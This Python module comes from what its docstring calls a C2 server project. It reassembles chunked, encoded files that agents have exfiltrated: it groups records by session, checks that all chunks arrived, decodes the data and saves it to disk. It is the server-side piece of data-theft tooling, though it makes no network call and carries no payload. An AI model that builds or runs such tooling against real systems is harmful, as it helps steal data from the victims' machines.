"""
File reconstruction module
Reassembles chunked exfiltrated files
Refactored from c2_server.py (Maria)
"""
import os
from pathlib import Path
from collections import defaultdict
import sys

# Ensure project root is in path
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

from common.config import RECONSTRUCTED_DIR
from common.utils import (
    verify_chunk_integrity,
    reconstruct_data,
    decode_file,
    format_bytes
)


class FileReconstructor:
    """Handles reconstruction of chunked files"""

    def __init__(self, output_dir: str = RECONSTRUCTED_DIR):
        self.output_dir = output_dir
        os.makedirs(output_dir, exist_ok=True)

    def group_by_session(self, exfil_data: list) -> dict:
        """Group exfiltration records by session ID"""
        grouped = defaultdict(list)

        for record in exfil_data:
            session_id = record.get('Session_ID')
            if session_id:
                grouped[session_id].append(record)

        return grouped

    def analyze_session(self, session_id: str, chunks: list) -> dict:
        """Analyze a session's completeness"""
        if not chunks:
            return {
                'session_id': session_id,
                'complete': False,
                'status': 'No chunks',
                'chunks_received': 0,
                'total_chunks': 0,
                'data_type': 'unknown'
            }

        total_chunks = chunks[0].get('Total_Chunks', 0)
        chunks_received = len(chunks)
        data_type = chunks[0].get('Type', 'unknown')
        first_timestamp = chunks[0].get('Timestamp', '')

        complete, status = verify_chunk_integrity(chunks)

        return {
            'session_id': session_id,
            'complete': complete,
            'status': status,
            'chunks_received': chunks_received,
            'total_chunks': total_chunks,
            'data_type': data_type,
            'first_timestamp': first_timestamp
        }

    def reconstruct_session(self, session_id: str, chunks: list, agent_id: str = 'unknown') -> str:
        """
        Reconstruct file from chunks
        Returns: path to reconstructed file
        """
        # Verify completeness
        complete, status = verify_chunk_integrity(chunks)
        if not complete:
            raise ValueError(f"Incomplete session: {status}")

        # Reconstruct data
        encoded_data = reconstruct_data(chunks)
        if not encoded_data:
            raise ValueError("Failed to reconstruct data")

        # Decode
        try:
            file_content = decode_file(encoded_data)
        except Exception as e:
            raise ValueError(f"Failed to decode data: {e}")

        # Save file
        data_type = chunks[0].get('Type', 'unknown')
        filename = f"{agent_id[:8]}_{session_id}_{data_type}"
        output_path = os.path.join(self.output_dir, filename)

        with open(output_path, 'wb') as f:
            f.write(file_content)

        file_size = len(file_content)
        print(f"[+] Reconstructed: {output_path}")
        print(f"    Size: {format_bytes(file_size)}")

        return output_path

    def reconstruct_all(self, exfil_data: list, agent_id: str = 'unknown') -> dict:
        """
        Reconstruct all complete sessions
        Returns: dict of session_id -> output_path
        """
        grouped = self.group_by_session(exfil_data)
        results = {}

        print(f"\n[*] Found {len(grouped)} session(s)")

        for session_id, chunks in grouped.items():
            analysis = self.analyze_session(session_id, chunks)

            print(f"\n[SESSION] {session_id}")
            print(f"  Type: {analysis['data_type']}")
            print(f"  Chunks: {analysis['chunks_received']}/{analysis['total_chunks']}")
            print(f"  Status: {analysis['status']}")

            if analysis['complete']:
                try:
                    output_path = self.reconstruct_session(session_id, chunks, agent_id)
                    results[session_id] = output_path
                except Exception as e:
                    print(f"  [!] Reconstruction failed: {e}")
                    results[session_id] = None
            else:
                print(f"  [!] Waiting for remaining chunks...")
                results[session_id] = None

        return results

    def list_reconstructed_files(self) -> list:
        """List all reconstructed files"""
        if not os.path.exists(self.output_dir):
            return []

        files = []
        for filename in os.listdir(self.output_dir):
            filepath = os.path.join(self.output_dir, filename)
            if os.path.isfile(filepath):
                size = os.path.getsize(filepath)
                files.append({
                    'filename': filename,
                    'path': filepath,
                    'size': size,
                    'size_human': format_bytes(size)
                })

        return sorted(files, key=lambda x: x['filename'])
